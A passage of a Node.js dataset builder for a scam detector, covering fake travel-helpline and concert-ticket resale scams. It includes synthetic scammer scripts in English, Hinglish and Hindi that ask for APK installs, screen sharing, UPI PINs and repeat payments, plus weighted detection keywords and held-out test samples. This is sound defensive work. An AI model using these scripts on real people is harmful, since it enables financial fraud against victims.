/**
 * Snoopy Part 2 Canonical Builder & Validator (Scam IDs 20-40)
 * Zero-dependency Node.js ES Module.
 *
 * Reads (READ-ONLY): Snoppy Required/scams_20_40.json
 * Writes:
 *   - core/dataset/parts/part_2_canonical.json
 *   - core/dataset/parts/part_2_hard_negatives.json
 */

import fs from 'node:fs';
import path from 'node:path';
import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';
import { normalizeForEmbedding, extractFeatures, refangForMatching } from './normalize.mjs';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const ROOT = path.resolve(__dirname, '..');

const SOURCE_PATH = path.join(ROOT, 'Snoppy Required', 'scams_20_40.json');
const OUT_CANONICAL = path.join(ROOT, 'core', 'dataset', 'parts', 'part_2_canonical.json');
const OUT_HARD_NEG = path.join(ROOT, 'core', 'dataset', 'parts', 'part_2_hard_negatives.json');

const VALID_CHANNELS = new Set([
  'sms', 'whatsapp', 'phone_call', 'email', 'telegram', 'instagram_dm',
  'facebook_marketplace', 'upi_app_collect', 'qr_code_offline', 'fake_website',
  'job_portal', 'dating_app', 'browser_popup', 'ivr_robocall', 'phone_settings', 'other'
]);

const VALID_SOURCE_TYPES = new Set(['scammer_message', 'scammer_call_script', 'user_report']);
const VALID_LANGUAGES = new Set(['en', 'hinglish', 'hi']);
const VALID_DOMAINS = new Set([
  'financial', 'impersonation', 'employment', 'romance_social',
  'malware_remote', 'ecommerce', 'government_legal', 'crypto_investment', 'telecom_utility'
]);
const VALID_VECTORS = new Set([
  'sms', 'whatsapp', 'voice_call', 'qr_upi', 'web_phishing', 'social_dm', 'app_install'
]);
const VALID_IMPERSONATED = new Set([
  'bank', 'police_cbi', 'utility', 'courier', 'employer', 'ecommerce', 'telecom', 'govt_tax', 'none'
]);
const VALID_RISK_LEVELS = new Set(['critical', 'high', 'medium', 'low']);
const VALID_SPLITS = new Set(['train', 'dev', 'held_out_synthetic']);
const VALID_HN_SPLITS = new Set(['calib_hn', 'held_out_synthetic']);

const CHANNEL_MAP = {
  'Phone call transcript': 'phone_call',
  'WhatsApp': 'whatsapp',
  'SMS': 'sms',
  'Instagram DM': 'instagram_dm',
  'Email': 'email',
  'WhatsApp forwarded message': 'whatsapp',
  'WhatsApp group': 'whatsapp',
  'Telegram': 'telegram',
  'Email attachment': 'email',
  'Voice note with AI-cloned child voice': 'whatsapp',
  'Fake donation page': 'fake_website',
  'Campaign page': 'fake_website',
  'Email/DM after donation': 'email',
  'Dating app / WhatsApp': 'dating_app',
  'Email/DM': 'email',
  'Fake app-store page': 'fake_website',
  'Fake popup on a phishing page': 'browser_popup',
  'WhatsApp/Slack': 'whatsapp',
  'Fake CAPTCHA web page': 'fake_website',
  'Fake error popup': 'browser_popup',
  'Email/chat': 'email',
  'OLX/WhatsApp': 'whatsapp',
  'Restaurant table sticker': 'qr_code_offline',
  'SMS/email': 'sms',
  'Email reply in an existing thread': 'email',
  'Fake bank login page': 'fake_website',
  'Captive portal': 'fake_website',
  'Available Wi-Fi list': 'other',
  'Popup after connection': 'browser_popup',
  'WhatsApp from a hijacked account': 'whatsapp',
  'Facebook': 'other'
};

function pad3(n) {
  return String(n).padStart(3, '0');
}

function pad2(n) {
  return String(n).padStart(2, '0');
}

function slugify(name) {
  return name
    .toLowerCase()
    .replace(/\(.*?\)/g, '')
    .replace(/[^a-z0-9]+/g, '-')
    .replace(/^-+|-+$/g, '');
}

function parseStageAnatomy(rawStages, stageExtras) {
  return rawStages.map((line, idx) => {
    const stageNo = idx + 1;
    const m = line.match(/^Stage\s+(\d+)\s*-\s*([^:]+):\s*(.+)$/i);
    const stageName = m ? m[2].trim() : `Stage ${stageNo}`;
    const scammerAction = m ? m[3].trim() : line.trim();
    const extra = stageExtras[idx];
    return {
      stage_no: stageNo,
      stage_name: stageName,
      kill_chain_phase: extra.phase,
      scammer_action: scammerAction,
      example_phrase: extra.phrase,
      observable_cues: extra.cues,
      user_intervention: extra.intervention,
      escalation_risk: extra.risk
    };
  });
}

function parseCrossRefs(crossLines, extraCrossRefs, scamNamesById) {
  const seen = new Set();
  const related = [];

  for (const line of crossLines) {
    const matches = line.match(/#(\d+)/g) || [];
    for (const token of matches) {
      const id = Number(token.slice(1));
      if (id >= 1 && id <= 78 && !seen.has(id)) {
        seen.add(id);
        const lower = line.toLowerCase();
        let relation = 'shared_pretext';
        if (lower.includes('apk') || lower.includes('qr') || lower.includes('upi') || lower.includes('otp') || lower.includes('credential') || lower.includes('dns')) {
          relation = 'shared_channel_mechanism';
        } else if (lower.includes('impersonat') || lower.includes('persona') || lower.includes('lookalike') || lower.includes('authority')) {
          relation = 'impersonation_sibling';
        } else if (lower.includes('shift') || lower.includes('enable') || lower.includes('escalat')) {
          relation = 'escalation_neighbor';
        }
        related.push({
          scam_id: id,
          snp_id: `SNP-${pad3(id)}`,
          relation,
          note: scamNamesById[id] ? `Cross-referenced with ${scamNamesById[id]}` : undefined
        });
      }
    }
  }

  for (const extra of extraCrossRefs) {
    if (!seen.has(extra.scam_id)) {
      seen.add(extra.scam_id);
      related.push({
        scam_id: extra.scam_id,
        snp_id: `SNP-${pad3(extra.scam_id)}`,
        relation: extra.relation
      });
    }
  }

  return related.map(({ note, ...rest }) => rest);
}

const KNOWN_SCAM_NAMES = {
  1: 'Fake Customer-Care Number Scam',
  2: 'Fake Refund-Agent Scam',
  3: 'Fake Customer-Support Scam',
  4: 'Fake Job-Offer or Registration-Fee Scam',
  5: 'Fake Work-from-Home Data-Entry Job Scam',
  6: 'Overseas Job and Visa Fraud',
  7: 'Digital-Arrest and Police-Impersonation Scam',
  9: 'Task-Based Job or Deposit Scam',
  10: 'Romance Scam',
  11: 'Remote-Access Support Scam',
  12: 'Business Email Compromise and Invoice Redirection',
  13: 'Cloned Family-Member Voice Scam',
  14: 'Cloned Boss or Executive Voice Scam',
  15: 'Deepfake Live-Video Impersonation',
  16: 'AI-Generated Relationship Identity or Catfishing',
  19: 'Fake Travel Booking or Holiday-Package Fraud',
  41: 'Social-Media Account Hijacking',
  42: 'Fake Legal Notice or Lawyer Scam',
  43: 'Ransomware Extortion',
  44: 'Phishing',
  45: 'Smishing',
  46: 'Vishing',
  47: 'Spear Phishing',
  48: 'Whaling',
  49: 'Fake E-Challan or Traffic-Fine Scam',
  50: 'Fake Online Store',
  51: 'OLX or Marketplace Buyer Scam',
  52: 'Fake Delivery-Fee Scam',
  54: 'Fake Cashback or Coupon Offer',
  56: 'Fake Social-Media Giveaway',
  58: 'Non-Delivery or Pay-and-Vanish Scam',
  59: 'Identity Theft or Non-Financial Account Takeover',
  60: 'Aadhaar or PAN Misuse',
  61: 'Doxxing and Cyberstalking',
  62: 'Fake Antivirus or Device Infected Pop-Up',
  63: 'Malicious APK or Sideloaded App',
  64: 'Fake Browser Extension',
  66: 'Fake Software Update or Cracked-Software Malware',
  67: 'Spyware or Stalkerware',
  68: 'Trojan or Keylogger Malware',
  69: 'Infostealer Malware and Session-Cookie Theft',
  71: 'SIM-Swap or SIM-Cloning Fraud',
  72: 'Fake Government Scheme or Benefit Scam',
  73: 'Fake Electricity or Gas Disconnection Threat',
  74: 'Fake Customs Officer or Gift-Parcel Fee Scam',
  77: 'Fake Matrimonial or Marriage-Profile Scam',
  78: 'Sugar-Dating Scam'
};

/**
 * Per-scam canonical specification & repaired/expanded multilingual content for IDs 20-40.
 */
const SCAM_SPECS = {
  20: {
    aliases: ['Fake Travel Helpline Scam', 'Poisoned Customer Care Number', 'MakeMyTrip/Airline Support Fraud', 'नकली कस्टमर केयर नंबर स्कैम'],
    category: 'impersonation_customer_support',
    taxonomy: { domain: 'impersonation', vector: 'voice_call', fraud_type: 'seo_poisoned_helpline_remote_takeover', impersonated_entity_type: 'ecommerce' },
    risk_level: 'critical',
    severity: { financial_impact: 'critical', identity_risk: 'high', urgency_pressure: 'high', target_vulnerability: ['travelers', 'senior_citizens', 'refund_seekers'] },
    profile: {
      what_it_is: 'Fraudsters seed fake hotel, airline, or travel-aggregator helpline numbers in search results, Google Maps, and social media replies. When victims call for booking changes or refunds, callers push screen-sharing apps or malicious APKs and trick them into Rs. 1 test transfers or UPI approvals that drain bank accounts.',
      summary: 'Fake travel/airline helplines found on search engines trick callers into installing screen-sharing apps or approving UPI debits.',
      boundaries: {
        includes: ['SEO-poisoned travel/hotel/airline helpline numbers', 'Fake support agents pushing AnyDesk/TeamViewer/APK for refunds', 'Rs. 1 verification transfer or UPI collect drain'],
        excludes: ['Direct inbound calls from fake bank agents without search-engine contact (#2)', 'Pure SMS phishing without helpline call (#45)'],
        closest_confusable_scam_ids: [1, 2, 3, 19]
      },
      how_it_unfolds: 'A traveler searches online for a hotel or airline cancellation number and dials a top sponsored or edited Maps listing. The impostor moves the conversation to WhatsApp, sends a remote-support APK or AnyDesk link to process the refund, and asks for a Rs. 1 verification payment while capturing PINs and OTPs over the shared screen.',
      updated_variants: ['Edited Google Maps business profiles for airport counters and hotels', 'WhatsApp Business bots mimicking airline refund desks', 'Malicious support APK with Android Accessibility abuse'],
      how_it_was_exposed: 'Reported by Times of India (Coimbatore, ₹18 lakh loss across ~50 victims) and documented in I4C/MHA advisories on SEO-poisoned customer care numbers.',
      actor_profile: 'Organized call-center rings running SEO/Maps hijacking and WhatsApp remote-access operations.',
      typical_targets: ['air_travelers', 'hotel_bookers', 'senior_citizens', 'refund_seekers'],
      typical_channels: ['phone_call', 'whatsapp', 'sms', 'fake_website'],
      scammer_goal: 'Remote device takeover and rapid bank/UPI account drain',
      what_they_steal: ['bank_funds_via_upi', 'card_cvv_and_otp', 'device_screen_control'],
      artifacts_requested: ['remote_access_app', 'upi_pin', 'test_transfer_rs_1', 'otp']
    },
    tactic_tags: ['brand_impersonation', 'off_platform_move', 'screen_share', 'apk_install', 'small_fee_hook', 'upi_or_qr_collect', 'urgency', 'stay_on_line'].map(t => t === 'upi_or_qr_collect' ? 'qr_or_collect_request' : t),
    psychological_triggers: ['frustration_relief', 'authority_trust', 'urgency', 'sunk_cost'],
    keywords_hinglish: ['customer care number fake', 'refund ke liye app install', 'anydesk download karo', 'ek rupaya bhejo verify ke liye', 'google pe number mila', 'whatsapp pe support link', 'screen share karo refund aayega', 'booking cancel refund atka'],
    keywords_hi: ['नकली कस्टमर केयर नंबर', 'रिफंड अटका हुआ है', 'स्क्रीन शेयर करने को कहा', 'एक रुपये का टेस्ट ट्रांसफर', 'एपीके ऐप इंस्टॉल करें', 'गूगल से मिला हेल्पलाइन नंबर', 'व्हाट्सएप सपोर्ट से कॉल', 'यूपीआई पिन से रिफंड'],
    weighted_keywords: [
      { term: 'install this support app', lang: 'en', weight: 0.92 },
      { term: 'share your screen', lang: 'en', weight: 0.90 },
      { term: 'test transfer', lang: 'en', weight: 0.88 },
      { term: 'ek rupaya bhejo refund ke liye', lang: 'hinglish', weight: 0.90 },
      { term: 'anydesk download karo', lang: 'hinglish', weight: 0.92 },
      { term: 'रिफंड के लिए स्क्रीन शेयर', lang: 'hi', weight: 0.92 },
      { term: 'एक रुपये का ट्रांसफर', lang: 'hi', weight: 0.88 }
    ],
    benign_lookalikes: [
      'Official in-app customer support chat inside the verified airline or travel booking app without any APK or screen share.',
      'Automated refund confirmation email stating the amount will credit back to the original payment method in 5-7 business days.'
    ],
    hi_user_reports: [
      'मैंने गूगल पर होटल कस्टमर केयर नंबर ढूंढा और कॉल किया, उन्होंने रिफंड के लिए व्हाट्सएप पर एक ऐप डाउनलोड करने और स्क्रीन शेयर करने को कहा।',
      'पहले खाता जांचने के नाम पर एक रुपये का यूपीआई पेमेंट करवाया और फिर कुछ ही मिनटों में खाते से लाखों रुपये कट गए।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: '24x7 Travel Refund Helpline: 1800-XXX-XXXX (Verified Support)', cues: ['search_ad_helpline', 'brand_impersonation'], intervention: 'Only dial support numbers listed inside your official booking app or on the official website.', risk: 'medium' },
      { phase: 'trust_building', phrase: 'Good morning, I see your booking ID MMTP482910 cancellation refund is stuck in the gateway.', cues: ['unsolicited_confirmation', 'urgency'], intervention: 'Do not share booking credentials or personal card info with an unverified caller.', risk: 'medium' },
      { phase: 'delivery_or_pivot', phrase: 'Please open WhatsApp and install our support app from hxxps://trip-help[.]example/support.apk so I can guide you.', cues: ['off_platform_move', 'apk_install', 'screen_share'], intervention: 'Never install APKs or remote-access apps like AnyDesk or TeamViewer for any refund.', risk: 'high' },
      { phase: 'extraction', phrase: 'Do a quick Rs. 1 test transfer and enter your UPI PIN to receive the Rs. 18,400 refund.', cues: ['small_fee_hook', 'qr_or_collect_request', 'otp_request'], intervention: 'Receiving a refund never requires entering a UPI PIN or sending Rs. 1.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Stay on the call, the server is syncing—do not close your banking app.', cues: ['stay_on_line', 'escalation_chain'], intervention: 'Disconnect immediately, uninstall the remote app, disable mobile data, and call 1930.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 3, source_type: 'scammer_call_script', text: 'MakeMyTrip customer care, good morning. Your refund of Rs. 18,450 is stuck in the payment gateway. To release it, install our support app from hxxps://mmt-refund-help[.]example/app.apk and share your screen. I will guide you step by step, do not worry.', signals: ['brand_impersonation', 'apk_install', 'screen_share'], next: 'Caller will watch the screen while requesting a Rs. 1 test transfer or UPI PIN entry.', interv: 'Disconnect immediately; genuine travel firms never ask you to install support APKs or share screens.' },
      { stage_no: 4, source_type: 'scammer_message', text: 'Sir, your hotel booking is cancelled and refund is pending. Please install the support tool at hxxps://staycare-support[.]example/tool and do a Rs. 1 test transfer to 98xxxxxx12 so we can verify your account. After that Rs. 14,999 will be credited within 10 minutes.', signals: ['apk_install', 'small_fee_hook', 'payment_request'], next: 'Scammer triggers multiple large UPI debits or steals OTPs visible on screen.', interv: 'Do not send Rs. 1 or install any link; check refund status strictly inside your booking app.' },
      { stage_no: 1, source_type: 'scammer_message', text: 'Dear Customer, your refund for booking ID MMTP482910 is on hold. Contact our 24x7 helpline 1800-XXX-4821 immediately. Keep your card and UPI details ready for instant processing.', signals: ['urgency', 'brand_impersonation', 'personal_data_request'], next: 'Calling the helpline leads to WhatsApp pivot and remote-access app installation.', interv: 'Ignore SMS helpline numbers; verify booking status directly in the official app.' }
    ],
    extra_samples: [
      { stage_no: 2, lang: 'en', channel: 'phone_call', source_type: 'scammer_call_script', split: 'train', text: 'Hello sir, I am calling from AirCare Refund Desk regarding your cancelled Delhi-Goa flight. Share your registered mobile number and open WhatsApp so I can send your refund claim form.', signals: ['brand_impersonation', 'off_platform_move', 'personal_data_request'], next: 'Scammer moves to WhatsApp and sends a screen-mirroring APK.', interv: 'Verify flight cancellation directly on the airline website or official app.' },
      { stage_no: 5, lang: 'en', channel: 'phone_call', source_type: 'scammer_call_script', split: 'held_out_synthetic', text: 'Do not disconnect the call sir, the payment gateway is refreshing. Approve the Rs. 45,000 verification prompt on your UPI app right now, it is auto-reversed in 30 seconds.', signals: ['stay_on_line', 'qr_or_collect_request', 'urgency'], next: 'Victim approves a live debit request and loses funds immediately.', interv: 'Hang up at once; entering a UPI PIN always debits money.' },
      { stage_no: 3, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Sir aapka hotel refund gateway mein atka hai. Yeh link hxxps://hotel-refund-desk[.]example/anydesk open karke screen share on kar dijiye, 5 minute mein paisa wapas aa jayega.', signals: ['off_platform_move', 'screen_share', 'link_click'], next: 'Scammer observes UPI PIN and bank balance over screen share.', interv: 'Screen share mat karein aur koi bhi app WhatsApp link se install na karein.' },
      { stage_no: 4, lang: 'hinglish', channel: 'phone_call', source_type: 'scammer_call_script', split: 'dev', text: 'Bhaiya account verify karne ke liye 98xxxxxx12 pe sirf Rs. 1 bhej do aur jo UPI collect request aayi hai usse PIN daal ke approve karo, refund turant credit hoga.', signals: ['small_fee_hook', 'qr_or_collect_request', 'otp_request'], next: 'Multiple high-value debits execute right after the Rs. 1 test.', interv: 'Paise paane ke liye kabhi PIN mat daaliye aur Rs. 1 bhi transfer mat kijiye.' },
      { stage_no: 2, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'नमस्ते सर, आपकी फ्लाइट कैंसिलेशन का Rs. 12,500 रिफंड होल्ड पर है। अभी हमारी हेल्पलाइन 98xxxxxx12 पर बात करें और व्हाट्सएप पर भेजा गया फॉर्म लिंक hxxps://fly-refund[.]example/form भरें।', signals: ['brand_impersonation', 'link_click', 'urgency'], next: 'स्कैमर स्क्रीन-शेयरिंग ऐप या एपीके भेजकर खाता खाली करने की कोशिश करेगा।', interv: 'आधिकारिक एयरलाइन ऐप के बाहर किसी नंबर या लिंक पर भरोसा न करें।' },
      { stage_no: 4, lang: 'hi', channel: 'phone_call', source_type: 'scammer_call_script', split: 'held_out_synthetic', text: 'मैडम, आपका रिफंड रिलीज करने के लिए पहले Rs. 1 का वेरिफिकेशन ट्रांसफर करें और मोबाइल पर आया OTP बताएं, वरना रिफंड आज रात लैप्स हो जाएगा।', signals: ['small_fee_hook', 'otp_request', 'deadline'], next: 'OTP या पिन साझा करते ही बैंक खाते से बड़ी रकम कट जाएगी।', interv: 'कॉल तुरंत काट दें; रिफंड के लिए कभी OTP या Rs. 1 ट्रांसफर नहीं लगता।' },
      { stage_no: 0, lang: 'hi', channel: 'other', source_type: 'user_report', split: 'train', text: 'मैंने गूगल पर मेकमायट्रिप का कस्टमर केयर नंबर सर्च किया था। कॉल करने पर उन्होंने व्हाट्सएप पर एक ऐप इंस्टॉल करवाया और Rs. 1 भेजने को कहा, जिसके बाद मेरे खाते से Rs. 1,80,000 निकल गए।', signals: ['brand_impersonation', 'apk_install', 'small_fee_hook'], next: 'खाते से अनधिकृत लेनदेन रोकने और रिपोर्ट करने की तत्काल आवश्यकता है।', interv: 'अंजान ऐप तुरंत अनइंस्टॉल करें, बैंक से खाता फ्रीज करवाएं और 1930 पर कॉल करें।' }
    ],
    warning: {
      en: 'This closely matches a known Fake Customer-Care Number pattern. Snoopy highlights pattern risk rather than certainty, but real travel and hotel companies never process refunds via WhatsApp APKs, screen sharing, or Rs. 1 test transfers. Verify inside the official app first.',
      hinglish: 'Yeh message ya call ek jaane-pehchaane Fake Customer-Care Number pattern se milta-julta lag raha hai. Asli company kabhi refund ke liye WhatsApp APK, screen share ya Rs. 1 test transfer nahi maangti. Official app mein check karein.',
      hi: 'यह संदेश या कॉल नकली कस्टमर केयर नंबर घोटाले के पैटर्न से मिलता-जुलता है। कोई भी असली कंपनी रिफंड के लिए व्हाट्सएप पर एपीके ऐप, स्क्रीन शेयर या Rs. 1 ट्रांसफर नहीं मांगती। कृपया आधिकारिक ऐप से ही जांच करें।'
    },
    preventive_actions: [
      'Never call customer-care numbers found via Google search ads or unverified Maps edits; use the official app or website.',
      'Never install APKs, AnyDesk, TeamViewer, or QuickSupport for any refund or KYC issue.',
      'Never send a Rs. 1 test transfer or enter your UPI PIN to receive a refund.'
    ],
    recovery: [
      'Disconnect the call, turn off mobile data/Wi-Fi, and uninstall any remote-access or APK app immediately.',
      'Call your bank fraud helpline to freeze UPI, net banking, and cards, and change passwords from a clean device.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 immediately.',
      'File a complaint at cybercrime.gov.in and report the number on Sanchar Saathi Chakshu.'
    ],
    extra_cross_refs: [
      { scam_id: 1, relation: 'impersonation_sibling' },
      { scam_id: 11, relation: 'shared_channel_mechanism' },
      { scam_id: 19, relation: 'shared_pretext' },
      { scam_id: 46, relation: 'shared_channel_mechanism' },
      { scam_id: 63, relation: 'shared_channel_mechanism' }
    ],
    likely_next: [31, 34, 38],
    extra_sources: []
  },

  21: {
    aliases: ['Fake Concert Ticket Resale', 'Fake BookMyShow Transfer Scam', 'IPL/Coldplay/Diljit Pass Fraud', 'नकली टिकट रीसेल स्कैम'],
    category: 'ecommerce_ticket_resale',
    taxonomy: { domain: 'ecommerce', vector: 'social_dm', fraud_type: 'advance_fee_ticket_resale_scam', impersonated_entity_type: 'ecommerce' },
    risk_level: 'high',
    severity: { financial_impact: 'high', identity_risk: 'low', urgency_pressure: 'high', target_vulnerability: ['concert_goers', 'students', 'sports_fans'] },
    profile: {
      what_it_is: 'Fraudsters post reels, stories, or replies claiming to have spare passes for sold-out concerts, cricket matches, or trains. After moving buyers to WhatsApp and showing edited screenshots or lookalike confirmation emails, they collect personal UPI/QR payments and demand repeat transfers for fake payment failures before blocking the buyer.',
      summary: 'Social-media sellers offer sold-out concert or match passes via personal UPI/QR, invent payment-failure excuses for repeat transfers, and vanish.',
      boundaries: {
        includes: ['Instagram/X/Telegram offers for sold-out event or travel tickets', 'Personal UPI/QR advance payment with edited BookMyShow/IRCTC confirmations', 'Repeat-payment excuse loops (GST, processing fee, payment not reflecting)'],
        excludes: ['Fake full holiday package websites (#19)', 'Standalone tampered merchant QR stickers (#34)'],
        closest_confusable_scam_ids: [19, 34, 58]
      },
      how_it_unfolds: 'Seeing a sold-out concert reel offering Gold passes at face value, the buyer messages the account and moves to WhatsApp. The seller shares fake proof of past deals, insists on full payment via personal UPI or QR, claims the first payment did not reflect, extracts a second transfer or processing fee, sends an invalid e-ticket email, and blocks the buyer.',
      updated_variants: ['Fake BookMyShow/Zomato District email confirmations from lookalike domains', 'Malicious fake IRCTC Rail Connect APK links', 'AI-edited Aadhaar/PAN photos shown as seller trust proof'],
      how_it_was_exposed: 'Documented in Times of India (Ahmedabad ₹28,500 Diljit pass fraud; Coldplay BookMyShow advisories; IRCTC fake ticketing warnings) and Reddit victim threads.',
      actor_profile: 'Social-media impersonators using burner accounts, stolen fan photos, and mule UPI IDs.',
      typical_targets: ['young_adults', 'concert_fans', 'cricket_fans', 'last_minute_travelers'],
      typical_channels: ['instagram_dm', 'whatsapp', 'email', 'telegram'],
      scammer_goal: 'Advance payment extraction and repeat-transfer fee looping',
      what_they_steal: ['advance_upi_payments', 'repeat_processing_fees'],
      artifacts_requested: ['upi_transfer', 'qr_payment', 'repeat_payment']
    },
    tactic_tags: ['too_good_to_true', 'off_platform_move', 'fake_receipt', 'prepaid_only', 'qr_or_collect_request', 'urgency', 'escalation_chain', 'stolen_photos'],
    psychological_triggers: ['fomo_scarcity', 'social_proof', 'sunk_cost', 'urgency'],
    keywords_hinglish: ['gold pass available', 'ticket transfer kar dunga', 'face value pe le lo', 'payment reflect nahi hua', 'dobara scan karo', 'friend cancel ho gaya', 'advance bhejo bookmyshow'],
    keywords_hi: ['नकली कॉन्सर्ट टिकट', 'गोल्ड पास उपलब्ध है', 'एडवांस यूपीआई पेमेंट', 'पेमेंट रिफ्लेक्ट नहीं हुआ', 'प्रोसेसिंग फीस मांगी', 'नकली बुकिंग ईमेल', 'ब्लॉक कर दिया'],
    weighted_keywords: [
      { term: 'payment not reflected', lang: 'en', weight: 0.90 },
      { term: 'gold passes', lang: 'en', weight: 0.80 },
      { term: 'transfer the ticket on bookmyshow after payment', lang: 'en', weight: 0.88 },
      { term: 'dobara pay karo extra refund kar dunga', lang: 'hinglish', weight: 0.92 },
      { term: 'ticket transfer ke liye advance', lang: 'hinglish', weight: 0.86 },
      { term: 'पेमेंट रिफ्लेक्ट नहीं हुआ दोबारा भेजें', lang: 'hi', weight: 0.92 },
      { term: 'फेस वैल्यू पर टिकट उपलब्ध', lang: 'hi', weight: 0.82 }
    ],
    benign_lookalikes: [
      'Official platform-hosted ticket transfer or verified resale flow inside BookMyShow/IRCTC where payment is escrowed by the platform.',
      'In-person physical wristband exchange at the venue box office with live ticket validation before paying.'
    ],
    hi_user_reports: [
      'मैंने इंस्टाग्राम रील देखकर कॉन्सर्ट के दो गोल्ड पास के लिए व्हाट्सएप पर बात की और क्यूआर कोड से Rs. 28,500 भेज दिए, फिर उन्होंने पेमेंट अटकने का बहाना बनाकर दोबारा पैसे मांगे।',
      'उन्होंने नकली बुकमायशो कन्फर्मेशन ईमेल भेजा, लेकिन गेट पर टिकट अमान्य निकला और विक्रेता ने मुझे ब्लॉक कर दिया।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: '2 Gold passes available for Ahmedabad show at face value, friend cancelled last minute—DM fast!', cues: ['too_good_to_true', 'urgency'], intervention: 'Avoid buying sold-out tickets from unverified social-media comments or reels.', risk: 'medium' },
      { phase: 'trust_building', phrase: 'Check these screenshots of my previous transfers and my Aadhaar photo, move to WhatsApp 98xxxxxx12.', cues: ['off_platform_move', 'social_proof', 'stolen_photos'], intervention: 'Screenshots and photos of ID cards are easily stolen or edited and prove nothing.', risk: 'medium' },
      { phase: 'extraction', phrase: 'Scan this QR and pay Rs. 14,500 via UPI first; I will transfer the passes on the app immediately after.', cues: ['prepaid_only', 'qr_or_collect_request'], intervention: 'Never pay full advance via personal UPI/QR outside an official platform escrow.', risk: 'high' },
      { phase: 'escalation', phrase: 'Payment not reflecting on my side due to server hold! Pay Rs. 14,500 again now or the window closes in 10 minutes.', cues: ['escalation_chain', 'deadline', 'fake_receipt'], intervention: 'Never send a second payment when a seller claims money did not reflect; verify in your own bank app.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Your e-ticket is attached from bookmyshow-confirm[.]example. (Account blocked / unreachable)', cues: ['lookalike_domain', 'fake_document'], intervention: 'Stop all transfers, preserve chat screenshots and UTRs, and report immediately to 1930.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 1, source_type: 'scammer_message', text: 'Hi, I have 2 Gold passes for the Ahmedabad concert this Saturday. My friend cannot go now. Face value Rs. 14,250 each. I will transfer the ticket on BookMyShow right after UPI payment. Serious buyers only.', signals: ['too_good_to_true', 'prepaid_only', 'urgency'], next: 'Seller will move chat to WhatsApp and send a QR code for full advance.', interv: 'Only purchase or transfer tickets through the official ticketing platform.' },
      { stage_no: 4, source_type: 'scammer_message', text: 'Payment not reflected on my side sir, maybe bank issue. Please scan this QR at hxxps://pay-ticket-qr[.]example/qr and pay Rs. 28,500 again, I will return the extra immediately. Ticket transfer window closes in 15 minutes.', signals: ['qr_or_collect_request', 'escalation_chain', 'deadline'], next: 'Seller invents GST or cancellation charges to squeeze another transfer.', interv: 'Do not scan or pay again; check your bank passbook and stop engaging.' },
      { stage_no: 5, source_type: 'scammer_message', text: 'From: bookmyshow-confirm@tickets-pass[.]example | Subject: Booking Confirmed - 2 Gold Passes (Rs. 28,500). Your e-ticket PDF is ready for download at hxxps://tickets-pass[.]example/eticket?id=BMS849201.', signals: ['lookalike_domain', 'fake_document', 'link_click'], next: 'Ticket fails at venue or link harvests credentials; seller blocks victim.', interv: 'Verify every booking directly inside the official BookMyShow app, never via external links.' }
    ],
    extra_samples: [
      { stage_no: 2, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Bro I am a genuine fan, not a tout. Here are screenshots of two passes I sold yesterday and my ID photo. Send Rs. 9,000 to 98xxxxxx34 via GPay and share screenshot so I lock your seats.', signals: ['social_proof', 'off_platform_move', 'prepaid_only'], next: 'After payment, seller claims transfer is blocked until a processing fee is paid.', interv: 'Never trust screenshots or unverified ID photos as proof of ticket ownership.' },
      { stage_no: 0, lang: 'en', channel: 'other', source_type: 'user_report', split: 'held_out_synthetic', text: 'I messaged an Instagram page selling two VIP passes for a sold-out show, paid Rs. 28,500 on WhatsApp, got a fake confirmation email, and then was blocked before the concert.', signals: ['too_good_to_true', 'off_platform_move', 'fake_document'], next: 'Money has moved to mule accounts; immediate cyber reporting is required.', interv: 'Report the UPI transaction ID on 1930 and cybercrime.gov.in right away.' },
      { stage_no: 1, lang: 'hinglish', channel: 'instagram_dm', source_type: 'scammer_message', split: 'train', text: 'Bhai Mumbai match ke 2 VIP pass pade hain, dost ka plan cancel ho gaya. Face value Rs. 8,500 mein de raha hoon, WhatsApp 98xxxxxx12 pe ping karo jaldi.', signals: ['too_good_to_true', 'off_platform_move', 'urgency'], next: 'WhatsApp par QR bhejkar advance UPI manga jayega.', interv: 'Social media DM se aaye saste ya sold-out ticket offers par advance mat bhejein.' },
      { stage_no: 4, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'dev', text: 'Sir aapka Rs. 17,000 abhi reflect nahi hua, shayad server hold hai. Dobara QR scan karke Rs. 17,000 bhej do, extra paisa 2 minute mein refund kar dunga warna slot chala jayega.', signals: ['escalation_chain', 'qr_or_collect_request', 'deadline'], next: 'Dusre payment ke baad seller GST charge maangega ya block kar dega.', interv: 'Ek baar kat chuke paise ke baad kabhi dobara payment na karein.' },
      { stage_no: 3, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'सर, मेरे पास कोल्डप्ले शो के 2 गोल्ड पास बचे हैं। आप अभी Rs. 12,000 यूपीआई 98xxxxxx12 पर भेजें, पेमेंट आते ही मैं ऐप से टिकट ट्रांसफर कर दूंगा।', signals: ['prepaid_only', 'payment_request', 'urgency'], next: 'पैसे लेने के बाद प्रोसेसिंग चार्ज या दोबारा पेमेंट का बहाना बनाया जाएगा।', interv: 'आधिकारिक ऐप के बाहर किसी अजनबी को एडवांस यूपीआई भुगतान न करें।' },
      { stage_no: 4, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'आपका पेमेंट बैंक सर्वर में अटका दिख रहा है। कृपया लिंक hxxps://pass-verify[.]example/pay पर जाकर Rs. 12,000 दोबारा भेजें और Rs. 1,500 ट्रांसफर फीस जोड़ें, अतिरिक्त राशि तुरंत वापस आ जाएगी।', signals: ['escalation_chain', 'link_click', 'advance_fee'], next: 'बार-बार पैसे लेने के बाद स्कैमर नंबर और अकाउंट ब्लॉक कर देगा।', interv: 'दोबारा भुगतान बिल्कुल न करें और अपने बैंक स्टेटमेंट में लेनदेन जांचें।' },
